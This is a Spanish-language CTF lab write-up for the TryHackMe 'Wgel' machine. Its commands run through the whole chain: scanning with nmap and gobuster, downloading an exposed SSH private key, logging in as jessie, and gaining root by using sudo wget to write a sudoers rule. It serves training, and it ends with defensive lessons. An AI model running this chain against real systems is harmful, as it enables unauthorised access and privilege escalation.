# Comandos explicados — LAB-019 Wgel CTF

Realiza la secuencia únicamente en la máquina asignada por TryHackMe. No guardes la clave privada, contraseñas ni valores de banderas en este repositorio.

## 1. Reconocimiento

~~~bash
nmap -sC -sV -oN nmap-inicial.txt 10.65.129.9
~~~

Nmap encontró SSH en 22/tcp y HTTP en 80/tcp. Los servicios identificados fueron OpenSSH 7.2p2 Ubuntu 4ubuntu2.8 y Apache 2.4.18.

## 2. Enumerar la web

~~~bash
curl -i http://10.65.129.9/
gobuster dir -u http://10.65.129.9/ -w /usr/share/dirb/wordlists/common.txt
curl -i http://10.65.129.9/sitemap/
curl -i http://10.65.129.9/sitemap/.ssh/
wget http://10.65.129.9/sitemap/.ssh/id_rsa
~~~

La portada daba una pista sobre Jessie. Gobuster encontró /sitemap/ y el índice de /sitemap/.ssh/ expuso id_rsa. La clave se descarga solo para usarla dentro del laboratorio.

## 3. Conectar por SSH

~~~bash
chmod 600 id_rsa
ssh -i id_rsa jessie@10.65.129.9
id
sudo -l
~~~

chmod 600 limita la lectura de la clave a su propietario, requisito que aplica OpenSSH. sudo -l enumera las órdenes autorizadas. En esta máquina se observó permiso para ejecutar wget como root.

## 4. Preparar la regla sudoers en el objetivo

En la sesión SSH de jessie, crea el archivo local que servirá Python:

~~~bash
printf '%s\n' 'jessie ALL=(root) NOPASSWD: /bin/bash' > /tmp/sudoers_jessie
cd /tmp
python3 -m http.server 8000 --bind 127.0.0.1
~~~

Deja el servidor activo en esa terminal. Abre una segunda sesión SSH como jessie y descarga el archivo usando el permiso sudo sobre wget:

~~~bash
sudo /usr/bin/wget http://127.0.0.1:8000/sudoers_jessie -O /etc/sudoers.d/jessie
sudo -l
sudo /bin/bash
id
whoami
~~~

Wget recibe una URL y una ruta de salida. Al poder ejecutarlo como root, el archivo descargado termina con propiedad privilegiada en /etc/sudoers.d/jessie. La regla nueva autoriza /bin/bash como root; id debe mostrar uid 0(root).

## 5. Revisar el resultado

Durante el laboratorio, la bandera de usuario se encontró en ~/Documents/user_flag.txt y la de root en /root/root_flag.txt. No copies los valores a un repositorio público.

## Resumen de aprendizaje

- Nmap reduce la superficie a servicios observados.
- Gobuster descubre rutas; revisar sus listados puede exponer archivos que no deberían estar publicados.
- Una clave SSH privada necesita control de acceso y nunca debe formar parte del document root.
- Las reglas sudo se analizan por la capacidad real que ofrece el binario, no solo por su nombre.
- Wget como root puede crear o reemplazar archivos del sistema si se permite controlar su salida.
